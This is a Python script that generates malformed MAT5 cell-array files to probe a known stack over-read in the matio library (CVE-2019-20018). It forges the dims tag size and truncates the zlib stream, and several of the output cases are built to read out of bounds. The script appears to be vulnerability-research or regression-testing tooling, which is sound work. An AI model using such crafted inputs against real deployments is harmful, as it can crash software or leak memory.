#!/usr/bin/env python3
"""Generate MAT5 cell files that probe the ReadNextCell dims-copy over-read
invariant of matio.cve-2019-20018.

Each file is a top-level 1x1 cell array whose single cell element is a matrix
whose dimensions subelement reports a chosen byte count (rank*4).  Two stream
shapes are produced:
  - do_clean=0 (stack-alias): the zlib stream ends right after the 8-byte
    dims tag, so InflateRankDims bails before allocating dims, leaving dims
    aliased to the 16-word stack buffer uncomp_buf while cells->rank is large.
  - do_clean=1 (heap): the dims data is present and the stream is complete,
    so InflateRankDims calloc's a separate dims buffer.

The over-read occurs on the stack-alias shape exactly when cells->rank >= 15
(it reads dims[14] = uncomp_buf[16], the first slot past the 64-byte buffer).

Usage: cellrank_make_cases.py OUTDIR HEADER128
HEADER128 is a file holding a valid 128-byte MAT5 header (copied from the PoC).
Not a driver against the library API: these are input files for matdump.
"""
import os, sys, struct, zlib

MAT_T_INT8=1; MAT_T_INT32=5; MAT_T_UINT32=6; MAT_T_MATRIX=14; MAT_T_COMPRESSED=15
MAT_C_CELL=1; MAT_C_DOUBLE=6

def u32(x): return struct.pack('<I', x & 0xffffffff)

def sub(typ, data):
    # 8-byte tag + data padded to multiple of 8
    pad = (-len(data)) % 8
    return u32(typ) + u32(len(data)) + data + b'\x00'*pad

def build_uncompressed(dims_size, with_dims_data, elem_class=MAT_C_DOUBLE, outer_dims=(1,1)):
    # outer matrix body
    af_outer = sub(MAT_T_UINT32, u32(MAT_C_CELL) + u32(0))      # array flags -> cell
    dims_outer = sub(MAT_T_INT32, b''.join(u32(d) for d in outer_dims))
    name_outer = sub(MAT_T_INT8, b'')                           # empty name
    # cell element matrix body
    af_elem = sub(MAT_T_UINT32, u32(elem_class) + u32(0))
    dims_tag = u32(MAT_T_INT32) + u32(dims_size)                # the crafted dims tag
    if with_dims_data:
        ndims = dims_size // 4
        data = b''.join(u32(1) for _ in range(ndims))
        pad = (-len(data)) % 8
        elem_body = af_elem + dims_tag + data + b'\x00'*pad + sub(MAT_T_INT8, b'')
    else:
        elem_body = af_elem + dims_tag   # stream ends right after the dims tag
    elem = u32(MAT_T_MATRIX) + u32(len(elem_body)) + elem_body
    outer_body = af_outer + dims_outer + name_outer + elem
    outer = u32(MAT_T_MATRIX) + u32(len(outer_body)) + outer_body
    return outer

def wrap(header, uncompressed):
    z = zlib.compress(uncompressed, 6)
    return header + u32(MAT_T_COMPRESSED) + u32(len(z)) + z

def main():
    outdir, hdrfile = sys.argv[1], sys.argv[2]
    header = open(hdrfile,'rb').read()[:128]
    assert len(header)==128
    os.makedirs(outdir, exist_ok=True)
    # (name, dims_size_bytes, with_dims_data)
    cases = [
        ("c_rank2",   8,     False),   # rank 2, stack-alias, in bounds
        ("c_rank13",  52,    False),   # rank 13, stack-alias, in bounds (dims[12]=ub[14])
        ("c_rank14",  56,    False),   # rank 14, stack-alias, last in-bounds (dims[13]=ub[15])
        ("c_rank15",  60,    False),   # rank 15, stack-alias, OOB (dims[14]=ub[16])
        ("c_rank16",  64,    False),   # rank 16, stack-alias, OOB
        ("c_rankbig", 65544, False),   # rank 16386, stack-alias, OOB (PoC shape)
        ("c_rank15_heap", 60, True),   # rank 15 but heap-backed dims (do_clean=1), in bounds
        ("c_rank2_heap",   8, True),   # rank 2 heap-backed, in bounds (valid-ish)
    ]
    for name, sz, wd in cases:
        data = wrap(header, build_uncompressed(sz, wd))
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(data)
        print("%-16s dims_size=%-6d rank=%-6d with_data=%s bytes=%d"%(name, sz, sz//4, wd, len(data)))

if __name__=='__main__':
    main()
